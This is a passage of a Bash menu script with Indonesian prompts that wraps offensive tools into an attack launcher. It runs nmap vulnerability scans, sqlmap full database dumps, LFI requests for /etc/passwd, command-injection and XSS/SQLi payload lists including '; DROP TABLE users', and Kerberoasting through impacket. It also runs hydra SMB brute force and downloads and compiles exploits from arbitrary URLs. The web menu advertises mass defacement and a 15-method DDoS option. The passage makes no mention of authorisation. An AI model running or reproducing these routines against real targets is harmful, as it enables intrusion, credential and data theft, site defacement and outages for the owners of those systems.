    echo -ne "${GREEN}[→]${NC} Rate (packets/sec, default: 1000): "
    read -r rate
    [[ -z "$rate" ]] && rate="1000"
    echo ""
    if command -v masscan &>/dev/null; then
        masscan -p"$ports" "$target" --rate="$rate" 2>/dev/null
    else
        warning "masscan tidak terinstall. Install: apt install masscan"
    fi
    pause
}

run_scan_udp() {
    banner
    header "UDP SCAN — UDP Port Scanning"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    echo -e "${YELLOW}Scanning top 100 UDP ports...${NC}"
    nmap -sU -T4 --top-ports 100 "$target" 2>/dev/null
    pause
}

run_scan_quick() {
    banner
    header "QUICK SCAN — Fast Top-Ports Scan"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/domain: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    nmap -T4 -F -sV "$target" 2>/dev/null
    pause
}

run_scan_live() {
    banner
    header "LIVE HOST DISCOVERY — Find Active Hosts"
    echo ""
    echo -ne "${GREEN}[→]${NC} Network CIDR (contoh: 192.168.1.0/24): "
    read -r cidr
    [[ -z "$cidr" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    nmap -sn -T4 "$cidr" 2>/dev/null
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 3: VULNERABILITY — Vulnerability Analysis
# ══════════════════════════════════════════════════════════════
show_hacker_cat3() {
    while true; do
        banner
        header " CAT 3 — VULNERABILITY (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Nmap Vuln Scripts — Nmap vulnerability detection"
        echo -e "${RED}  2)${NC} SQLMap            — Automatic SQL injection tool"
        echo -e "${RED}  3)${NC} Nikto             — Web server scanner"
        echo -e "${RED}  4)${NC} SearchSploit      — Exploit-DB search"
        echo -e "${RED}  5)${NC} OpenVAS Launcher  — Open vulnerability scanner"
        echo -e "${RED}  6)${NC} WPScan            — WordPress vulnerability scanner"
        echo -e "${RED}  7)${NC} JoomScan          — Joomla vulnerability scanner"
        echo -e "${RED}  8)${NC} Droopescan        — Drupal vulnerability scanner"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_vuln_nmap ;;
            2) run_vuln_sqlmap ;;
            3) run_vuln_nikto ;;
            4) run_vuln_searchsploit ;;
            5) run_vuln_openvas ;;
            6) run_vuln_wpscan ;;
            7) run_vuln_joomscan ;;
            8) run_vuln_droopescan ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_vuln_nmap() {
    banner
    header "NMAP VULN SCRIPTS — Vulnerability Detection"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    echo -e "${YELLOW}Menjalankan vulnerability scan...${NC}"
    echo ""
    nmap --script vuln -T4 "$target" 2>/dev/null
    pause
}

run_vuln_sqlmap() {
    banner
    header "SQLMAP — Automatic SQL Injection Tool"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/page.php?id=1): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "sqlmap"
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) Quick check (banner)"
    echo "  2) Full dump all databases"
    echo "  3) Interactive mode"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r sql_choice
    case $sql_choice in
        1) sqlmap -u "$url" --batch --banner 2>/dev/null ;;
        2) sqlmap -u "$url" --batch --dump-all 2>/dev/null ;;
        3) sqlmap -u "$url" 2>/dev/null ;;
        *) sqlmap -u "$url" --batch 2>/dev/null ;;
    esac
    pause
}

run_vuln_nikto() {
    banner
    header "NIKTO — Web Server Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nikto"
    echo ""
    echo -e "${YELLOW}Menjalankan Nikto scan...${NC}"
    nikto -h "$url" 2>/dev/null
    pause
}

run_vuln_searchsploit() {
    banner
    header "SEARCHSPLOIT — Exploit-DB Search"
    echo ""
    echo -ne "${GREEN}[→]${NC} Search term (contoh: apache 2.4.49): "
    read -r term
    [[ -z "$term" ]] && { warning "Batal"; pause; return; }
    install_if_missing "exploitdb"
    echo ""
    if command -v searchsploit &>/dev/null; then
        searchsploit "$term" 2>/dev/null
    else
        warning "searchsploit tidak terinstall."
        echo -e "${YELLOW}Install: apt install exploitdb${NC}"
        echo ""
        info "Fallback: online search..."
        curl -s "https://www.exploit-db.com/search?q=$(echo "$term" | tr ' ' '+')" 2>/dev/null | grep -oP 'href="/exploits/\d+"' | head -20
    fi
    pause
}

run_vuln_openvas() {
    banner
    header "OPENVAS LAUNCHER — Open Vulnerability Scanner"
    echo ""
    install_tool_wrapper "OpenVAS" "gvm-start" "gvm"
    if command -v gvm-start &>/dev/null; then
        echo ""
        echo -e "${YELLOW}Pilih aksi:${NC}"
        echo "  1) Start OpenVAS/GVM services"
        echo "  2) Check status"
        echo "  3) Open browser to GVM web UI"
        echo ""
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r gvm_choice
        case $gvm_choice in
            1) gvm-start 2>/dev/null ;;
            2) gvm-check-status 2>/dev/null ;;
            3) xdg-open https://127.0.0.1:9392 2>/dev/null || echo "Open: https://127.0.0.1:9392" ;;
        esac
    else
        warning "OpenVAS/GVM tidak tersedia."
        echo -e "${YELLOW}Install: apt install gvm && gvm-setup${NC}"
    fi
    pause
}

run_vuln_wpscan() {
    banner
    header "WPSCAN — WordPress Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/wordpress): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "wpscan"
    if command -v wpscan &>/dev/null; then
        echo ""
        echo -e "${YELLOW}Menjalankan WPScan...${NC}"
        wpscan --url "$url" --no-update 2>/dev/null
    else
        warning "wpscan tidak terinstall."
        echo -e "${YELLOW}Install: apt install wpscan${NC}"
        echo ""
        wpscan --url "$url" 2>/dev/null || echo "Gagal: wpscan tidak ditemukan"
    fi
    pause
}

run_vuln_joomscan() {
    banner
    header "JOOMSCAN — Joomla Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/joomla): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "joomscan"
    if command -v joomscan &>/dev/null; then
        echo ""
        joomscan -u "$url" 2>/dev/null
    else
        warning "joomscan tidak terinstall."
        echo -e "${YELLOW}Install: apt install joomscan${NC}"
        echo ""
        echo -e "${YELLOW}Manual: periksa robots.txt, README, admin${NC}"
        curl -s "$url/robots.txt" 2>/dev/null | head -20
        curl -s "$url/README.txt" 2>/dev/null | head -5
    fi
    pause
}

run_vuln_droopescan() {
    banner
    header "DROOPESCAN — Drupal Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/drupal): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    if command -v droopescan &>/dev/null; then
        echo ""
        droopescan scan drupal -u "$url" 2>/dev/null
    else
        warning "droopescan tidak terinstall."
        echo -e "${YELLOW}Install: pip install droopescan${NC}"
        echo ""
        echo -e "${YELLOW}Manual: periksa CHANGELOG, admin, node${NC}"
        curl -s "$url/CHANGELOG.txt" 2>/dev/null | head -10
        curl -s "$url/robots.txt" 2>/dev/null | head -20
    fi
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 4: EXPLOITATION — Exploit & Gain Access
# ══════════════════════════════════════════════════════════════
show_hacker_cat4() {
    while true; do
        banner
        header " CAT 4 — EXPLOITATION (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Metasploit        — Launch Metasploit Framework"
        echo -e "${RED}  2)${NC} SearchSploit      — Search & use exploits"
        echo -e "${RED}  3)${NC} Compile Exploit   — Download & compile exploit"
        echo -e "${RED}  4)${NC} Web Exploit       — Web-based exploit runner"
        echo -e "${RED}  5)${NC} Local Exploit     — Local privilege escalation"
        echo -e "${RED}  6)${NC} Remote Exploit    — Remote exploit launcher"
        echo -e "${RED}  7)${NC} Kerberos Exploit  — Kerberos attacks"
        echo -e "${RED}  8)${NC} SMB Exploit       — SMB exploit runner"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_exploit_metasploit ;;
            2) run_exploit_searchsploit ;;
            3) run_exploit_compile ;;
            4) run_exploit_web ;;
            5) run_exploit_local ;;
            6) run_exploit_remote ;;
            7) run_exploit_kerberos ;;
            8) run_exploit_smb ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_exploit_metasploit() {
    banner
    header "METASPLOIT — Launch Metasploit Framework"
    echo ""
    install_if_missing "metasploit-framework"
    if command -v msfconsole &>/dev/null; then
        echo -e "${YELLOW}Pilih mode:${NC}"
        echo "  1) msfconsole interactive"
        echo "  2) Search exploit (masukkan keyword)"
        echo "  3) Resource script"
        echo ""
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r msf_mode
        case $msf_mode in
            1) msfconsole -q 2>/dev/null ;;
            2)
                echo -ne "${GREEN}[→]${NC} Keyword: "
                read -r keyword
                msfconsole -q -x "search $keyword; exit" 2>/dev/null
                ;;
            3)
                echo -ne "${GREEN}[→]${NC} Path ke .rc file: "
                read -r rc_file
                [[ -f "$rc_file" ]] && msfconsole -q -r "$rc_file" 2>/dev/null || warning "File not found"
                ;;
        esac
    else
        warning "Metasploit tidak terinstall."
        echo -e "${YELLOW}Install: apt install metasploit-framework${NC}"
    fi
    pause
}

run_exploit_searchsploit() {
    banner
    header "SEARCHSPLOIT — Search & Use Exploits"
    echo ""
    echo -ne "${GREEN}[→]${NC} Search term: "
    read -r term
    [[ -z "$term" ]] && { warning "Batal"; pause; return; }
    install_if_missing "exploitdb"
    if command -v searchsploit &>/dev/null; then
        echo ""
        searchsploit "$term" 2>/dev/null
        echo ""
        echo -ne "${GREEN}[→]${NC} Download/mirror exploit? Masukkan nomor (0 = skip): "
        read -r exp_num
        if [[ "$exp_num" -gt 0 ]]; then
            searchsploit -m "$exp_num" 2>/dev/null && success "Exploit didownload!" || warning "Gagal download"
        fi
    else
        warning "searchsploit tidak ada."
        echo -e "${YELLOW}Install: apt install exploitdb${NC}"
    fi
    pause
}

run_exploit_compile() {
    banner
    header "COMPILE EXPLOIT — Download & Compile Exploit Source"
    echo ""
    echo -ne "${GREEN}[→]${NC} URL atau path ke source code exploit (.c/.py): "
    read -r exp_source
    [[ -z "$exp_source" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Output binary name: "
    read -r out_name
    [[ -z "$out_name" ]] && out_name="exploit"
    local out_dir="$BH_DIR/output/exploits"
    mkdir -p "$out_dir"
    if [[ "$exp_source" =~ ^https?:// ]]; then
        info "Downloading exploit..."
        curl -s -L -o "$out_dir/$out_name.c" "$exp_source" 2>/dev/null
        exp_source="$out_dir/$out_name.c"
    fi
    if [[ -f "$exp_source" ]]; then
        if [[ "$exp_source" == *.c ]]; then
            install_if_missing "gcc"
            info "Compiling with gcc..."
            gcc -o "$out_dir/$out_name" "$exp_source" 2>/dev/null
            if [[ $? -eq 0 ]]; then
                chmod +x "$out_dir/$out_name"
                success "Compiled: $out_dir/$out_name"
            else
                error "Compile gagal. Coba manual."
            fi
        elif [[ "$exp_source" == *.py ]]; then
            cp "$exp_source" "$out_dir/$out_name.py"
            chmod +x "$out_dir/$out_name.py"
            success "Copied: $out_dir/$out_name.py"
        else
            cp "$exp_source" "$out_dir/$out_name"
            chmod +x "$out_dir/$out_name"
            success "Copied: $out_dir/$out_name"
        fi
    else
        warning "Source file tidak ditemukan."
    fi
    pause
}

run_exploit_web() {
    banner
    header "WEB EXPLOIT — Web-based Exploit Runner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih tipe web exploit:${NC}"
    echo "  1) LFI/RFI check"
    echo "  2) Path traversal check"
    echo "  3) Command injection check"
    echo "  4) Upload form check"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r web_exp
    case $web_exp in
        1)
            echo -e "${YELLOW}Checking LFI:${NC}"
            curl -s "$url/../../../etc/passwd" 2>/dev/null | head -10
            curl -s "$url?file=../../../etc/passwd" 2>/dev/null | head -10
            ;;
        2)
            echo -e "${YELLOW}Checking path traversal:${NC}"
            curl -s -H "Host: localhost" "$url" 2>/dev/null | head -20
            curl -s "$url/..;/..;/..;/etc/passwd" 2>/dev/null | head -10
            ;;
        3)
            echo -e "${YELLOW}Checking command injection:${NC}"
            curl -s "$url?cmd=id" 2>/dev/null
            curl -s -G -d "q=;id" "$url" 2>/dev/null
            ;;
        4)
            echo -e "${YELLOW}Checking file upload:${NC}"
            echo -e "${GREEN}Upload form biasanya di:${NC} $url/upload.php, $url/uploads/"
            curl -s "$url" 2>/dev/null | grep -i "upload\|file\|submit.*input.*file" | head -10
            ;;
    esac
    pause
}

run_exploit_local() {
    banner
    header "LOCAL EXPLOIT — Local Privilege Escalation"
    echo ""
    echo -e "${YELLOW}══════ SYSTEM INFO ══════${NC}"
    uname -a
    echo ""
    echo -e "${YELLOW}══════ KERNEL ══════${NC}"
    cat /proc/version 2>/dev/null || uname -r
    echo ""
    echo -e "${YELLOW}══════ SUDO PRIVILEGES ══════${NC}"
    sudo -l 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ SUID BINARIES ══════${NC}"
    find / -perm -4000 -type f 2>/dev/null | head -20
    echo ""
    echo -e "${YELLOW}══════ WRITABLE SCRIPTS IN PATH ══════${NC}"
    for dir in $(echo "$PATH" | tr ':' ' '); do
        [ -w "$dir" ] && echo -e "${RED}[WRITABLE]${NC} $dir"
    done
    echo ""
    echo -e "${YELLOW}Search kernel exploits: searchsploit linux kernel $(uname -r | cut -d- -f1)${NC}"
    pause
}

run_exploit_remote() {
    banner
    header "REMOTE EXPLOIT — Remote Exploit Launcher"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    echo -ne "${GREEN}[→]${NC} Port: "
    read -r port
    echo -ne "${GREEN}[→]${NC} Service name (ssh/ftp/http): "
    read -r service
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Mencari exploit untuk $service...${NC}"
    if command -v searchsploit &>/dev/null; then
        searchsploit "$service" 2>/dev/null | head -20
    fi
    echo ""
    echo -e "${YELLOW}Service fingerprint:${NC}"
    nmap -sV -p "$port" "$target" 2>/dev/null | grep -A 2 "$port"
    pause
}

run_exploit_kerberos() {
    banner
    header "KERBEROS EXPLOIT — Kerberos Attacks"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target domain (contoh: domain.local): "
    read -r domain
    echo -ne "${GREEN}[→]${NC} Target DC IP: "
    read -r dc_ip
    [[ -z "$domain" ]] && { warning "Batal"; pause; return; }
    install_if_missing "impacket-scripts"
    echo ""
    echo -e "${YELLOW}Pilih attack:${NC}"
    echo "  1) AS-REP Roasting"
    echo "  2) Kerberoasting"
    echo "  3) Golden Ticket (butuh krbtgt hash)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r krb_choice
    case $krb_choice in
        1)
            echo -ne "${GREEN}[→]${NC} Usernames file: "
            read -r user_file
            [[ -z "$user_file" ]] && user_file="/usr/share/wordlists/dirb/common.txt"
            if command -v impacket-GetNPUsers &>/dev/null; then
                impacket-GetNPUsers -dc-ip "$dc_ip" -usersfile "$user_file" "$domain/" 2>/dev/null
            else
                warning "impacket-GetNPUsers tidak ada"
            fi
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Username (with domain\\user): "
            read -r krb_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs krb_pass
            echo ""
            if command -v impacket-GetUserSPNs &>/dev/null; then
                impacket-GetUserSPNs -dc-ip "$dc_ip" "$domain/$krb_user:$krb_pass" 2>/dev/null
            else
                warning "impacket-GetUserSPNs tidak ada"
            fi
            ;;
        3)
            echo -e "${YELLOW}Butuh: krbtgt hash, domain SID${NC}"
            echo -e "${YELLOW}Mimikatz: lsadump::dcsync /user:krbtgt${NC}"
            echo -e "${YELLOW}Impacket: ticketer.py${NC}"
            ;;
    esac
    pause
}

run_exploit_smb() {
    banner
    header "SMB EXPLOIT — SMB Exploit Runner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "impacket-scripts"
    install_if_missing "smbclient"
    echo ""
    echo -e "${YELLOW}Pilih tipe:${NC}"
    echo "  1) SMB Enumeration (shares, users)"
    echo "  2) SMB Brute Force"
    echo "  3) EternalBlue check (MS17-010)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r smb_choice
    case $smb_choice in
        1)
            info "Enumerating SMB..."
            smbclient -L "//$target" -N 2>/dev/null || echo "Gagal null session"
            if command -v impacket-smbclient &>/dev/null; then
                impacket-smbclient "$target" 2>/dev/null
            fi
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Username: "
            read -r smb_user
            echo -ne "${GREEN}[→]${NC} Password list: "
            read -r pass_list
            [[ -z "$pass_list" ]] && pass_list="/usr/share/wordlists/dirb/common.txt"
            if command -v hydra &>/dev/null; then
                hydra -l "$smb_user" -P "$pass_list" smb://"$target" 2>/dev/null
            else
                warning "hydra tidak tersedia"
            fi
            ;;
        3)
            info "Checking EternalBlue..."
            nmap -p445 --script smb-vuln-ms17-010 "$target" 2>/dev/null
            ;;
    esac
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 5: WEB HACKING — Web Application Pen Testing
# ══════════════════════════════════════════════════════════════
show_hacker_cat5() {
    while true; do
        banner
        header " CAT 5 — WEB HACKING (9+ tools)"
        echo ""
        echo -e "${RED}  1)${NC} SQL Injection     — SQLMap / manual SQLi"
        echo -e "${RED}  2)${NC} XSS Scanner       — Cross-site scripting detection"
        echo -e "${RED}  3)${NC} Directory Busting — Brute-force directories"
        echo -e "${RED}  4)${NC} Nikto Scan        — Web server vulnerability scan"
        echo -e "${RED}  5)${NC} WPScan            — WordPress vulnerability scan"
        echo -e "${RED}  6)${NC} JoomScan          — Joomla vulnerability scan"
        echo -e "${RED}  7)${NC} BurpSuite         — Launch Burp Suite proxy"
        echo -e "${RED}  8)${NC} WhatWeb           — Website fingerprinting"
        echo -e "${RED}  9)${NC} DEFACE            — Web Defacement (massal)"
        echo -e "${RED} 10)${NC} DDOS              — 15 metode DDoS full layer"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_web_sqli ;;
            2) run_web_xss ;;
            3) run_web_dirbust ;;
            4) run_web_nikto ;;
            5) run_web_wpscan ;;
            6) run_web_joomscan ;;
            7) run_web_burp ;;
            8) run_web_whatweb ;;
            9) run_web_deface ;;
            10) run_ddos ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_web_sqli() {
    banner
    header "SQL INJECTION — SQLMap & Manual SQLi Check"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/page.php?id=1): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) SQLMap — Full auto injection"
    echo "  2) Manual check — Tautology / error based"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r sqli_mode
    case $sqli_mode in
        1)
            install_if_missing "sqlmap"
            sqlmap -u "$url" --batch 2>/dev/null
            ;;
        2)
            echo -e "${YELLOW}Testing basic SQLi payloads...${NC}"
            echo ""
            for payload in "'" "''" "' OR '1'='1" "' OR '1'='1' --" "' UNION SELECT 1,2,3 --" "' AND 1=1 --" "' AND 1=2 --" "\" OR \"1\"=\"1" "\" AND 1=1 --" "; DROP TABLE users --" "' OR 1=1#"; do
                local encoded=$(echo -n "$payload" | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.read().strip()))" 2>/dev/null)
                local test_url=$(echo "$url" | python3 -c "import sys; parts=sys.stdin.read().split('?'); import urllib.parse; q=urllib.parse.parse_qs(parts[1]); k=list(q.keys())[0]; q[k]=['$payload']; print(parts[0]+'?'+urllib.parse.urlencode(q, doseq=True))" 2>/dev/null)
                [[ -z "$test_url" ]] && continue
                local resp=$(curl -s -o /dev/null -w "%{size_download} %{http_code}" "$test_url" 2>/dev/null)
                echo -e "[$resp] $payload"
            done
            ;;
    esac
    pause
}

run_web_xss() {
    banner
    header "XSS SCANNER — Cross-Site Scripting Detection"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/search.php?q=test): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Testing XSS payloads...${NC}"
    echo ""
    for payload in "<script>alert(1)</script>" "<img src=x onerror=alert(1)>" "\" onmouseover=alert(1) x=\"" "'-alert(1)-'" "<svg onload=alert(1)>" "<input autofocus onfocus=alert(1)>" "';alert(1);//" "<iframe src=javascript:alert(1)>" "<details open ontoggle=alert(1)>"; do
        local encoded=$(echo -n "$payload" | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.read().strip()))" 2>/dev/null)
        local test_url=$(echo "$url" | sed "s|=test|=$encoded|" 2>/dev/null)
        [[ -z "$test_url" ]] && test_url="$url"
        local resp=$(curl -s "$test_url" 2>/dev/null)
        echo -e "${GREEN}[*]${NC} Payload: $payload"
        if echo "$resp" | grep -qi "alert(1)\|<img src=x\|<svg onload"; then
            echo -e "${RED}[!] XSS mungkin terdeteksi!${NC}" | head -1
        fi
    done
    pause
}

run_web_dirbust() {
    banner
    header "DIRECTORY BUSTING — Brute-force Directories & Files"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Wordlist (default: /usr/share/wordlists/dirb/common.txt): "
    read -r wordlist
    [[ -z "$wordlist" ]] && wordlist="/usr/share/wordlists/dirb/common.txt"
    [[ ! -f "$wordlist" ]] && {
        wordlist="/tmp/fs_dirbust.txt"
        for w in admin login config backup test dev api v1 v2 static assets images css js uploads downloads tmp logs private includes src lib data sql db database phpmyadmin panel cpanel dashboard user users server status help doc docs readme changelog license about contact wp-admin wp-content wp-includes administrator components modules files file download shell cmd exec exploit; do
            echo "$w" >> "$wordlist"
        done
    }
    echo ""
    information "Brute-forcing directories..."
    install_if_missing "ffuf"
    if command -v ffuf &>/dev/null; then
        ffuf -u "$url/FUZZ" -w "$wordlist" -mc 200,204,301,302,403,500 -t 50 -c 2>/dev/null
    else
        for dir in $(cat "$wordlist"); do
            local code=$(curl -s -o /dev/null -w "%{http_code}" "$url/$dir" 2>/dev/null)
            if [[ "$code" != "404" && -n "$code" ]]; then
                echo -e "${GREEN}[$code]${NC} $url/$dir"
            fi
        done
    fi
    pause
}

run_web_nikto() {
    banner
    header "NIKTO — Web Server Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nikto"
    echo ""
    nikto -h "$url" 2>/dev/null
    pause
}

run_web_wpscan() {
    banner
    header "WPSCAN — WordPress Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "wpscan"
    if command -v wpscan &>/dev/null; then
        echo ""
        wpscan --url "$url" --no-update 2>/dev/null
    else
        warning "wpscan tidak ada."
        echo -e "${YELLOW}Install: apt install wpscan${NC}"
    fi
    pause
}

run_web_joomscan() {
    banner
    header "JOOMSCAN — Joomla Vulnerability Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "joomscan"
    if command -v joomscan &>/dev/null; then
        echo ""
        joomscan -u "$url" 2>/dev/null
    else
        warning "joomscan tidak ada."
        echo -e "${YELLOW}Install: apt install joomscan${NC}"
    fi
    pause
}

run_web_burp() {
    banner
    header "BURPSUITE — Launch Burp Suite Proxy"
    echo ""
    install_if_missing "burpsuite"
    if command -v burpsuite &>/dev/null; then
        echo -e "${YELLOW}Launching Burp Suite...${NC}"
        burpsuite &
        echo -e "${GREEN}Burp Suite diluncurkan!${NC}"
    else
        warning "burpsuite tidak terinstall."
        echo -e "${YELLOW}Install: apt install burpsuite${NC}"
        echo ""
        echo -e "${YELLOW}Atau jalankan: java -jar /path/to/burpsuite.jar${NC}"
    fi
    pause
}

run_web_whatweb() {
    banner
    header "WHATWEB — Website Fingerprinting"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    install_if_missing "whatweb"
    if command -v whatweb &>/dev/null; then
        echo ""
        whatweb "$url" 2>/dev/null
    else
        warning "whatweb tidak ada."
        echo -e "${YELLOW}Install: apt install whatweb${NC}"
        echo ""
        info "Fallback: curl headers..."
        curl -s -I -L "$url" 2>/dev/null
    fi
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 6: PASSWORD — Password Cracking Attacks
# ══════════════════════════════════════════════════════════════
show_hacker_cat6() {
    while true; do
        banner
        header " CAT 6 — PASSWORD (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} John the Ripper   — Password cracking"
        echo -e "${RED}  2)${NC} Hashcat           — GPU-accelerated cracking"
        echo -e "${RED}  3)${NC} Hydra             — Online brute force"
        echo -e "${RED}  4)${NC} Crunch            — Wordlist generator"
        echo -e "${RED}  5)${NC} CeWL              — Custom wordlist from website"
        echo -e "${RED}  6)${NC} Rainbow Crack     — Rainbow table attack"
        echo -e "${RED}  7)${NC} Wordlist Tools    — Wordlist management"
        echo -e "${RED}  8)${NC} ZIP/PDF Crack     — Archive & document cracking"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_pass_john ;;
            2) run_pass_hashcat ;;
            3) run_pass_hydra ;;
            4) run_pass_crunch ;;
            5) run_pass_cewl ;;
            6) run_pass_rainbow ;;
            7) run_pass_wordlist ;;
            8) run_pass_zip ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_pass_john() {
    banner
    header "JOHN THE RIPPER — Password Cracking"
    echo ""
    install_if_missing "john"
    echo -ne "${GREEN}[→]${NC} Path to hash file: "
    read -r hash_file
    [[ -z "$hash_file" || ! -f "$hash_file" ]] && { warning "File gak ditemukan!"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Wordlist (default: $BH_DIR/wordlists/passwords/common.txt): "
    read -r wordlist
    [[ -z "$wordlist" ]] && wordlist="$BH_DIR/wordlists/passwords/common.txt"
    [[ ! -f "$wordlist" ]] && {
        wordlist="/usr/share/wordlists/rockyou.txt"
        [[ ! -f "$wordlist" ]] && wordlist="/tmp/fs_pass.txt" && echo -e "password\n123456\nadmin\nroot\npassw0rd" > "$wordlist"
    }
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) Single crack mode (fast)"
    echo "  2) Wordlist mode"
    echo "  3) Incremental mode (brute force)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r john_mode
    case $john_mode in
        1) john --single "$hash_file" 2>/dev/null ;;
        2) john --wordlist="$wordlist" "$hash_file" 2>/dev/null ;;
        3) john --incremental "$hash_file" 2>/dev/null ;;
        *) john "$hash_file" 2>/dev/null ;;
    esac
    echo ""
    john --show "$hash_file" 2>/dev/null
    pause
}

run_pass_hashcat() {
    banner
    header "HASHCAT — GPU-Accelerated Password Cracking"
    echo ""
    install_if_missing "hashcat"
    echo -ne "${GREEN}[→]${NC} Path to hash file: "
    read -r hash_file
    [[ -z "$hash_file" || ! -f "$hash_file" ]] && { warning "File gak ditemukan!"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Hash type (0=MD5, 100=SHA1, 1400=SHA256, 1800=SHA512, 3200=bcrypt, 1000=NTLM): "
    read -r hash_type
    [[ -z "$hash_type" ]] && hash_type="0"
    echo -ne "${GREEN}[→]${NC} Wordlist: "
    read -r wordlist
    [[ -z "$wordlist" ]] && wordlist="$BH_DIR/wordlists/passwords/common.txt"
    [[ ! -f "$wordlist" ]] && wordlist="/usr/share/wordlists/rockyou.txt"
    echo ""
    echo -e "${YELLOW}Menjalankan hashcat...${NC}"
    if command -v hashcat &>/dev/null; then
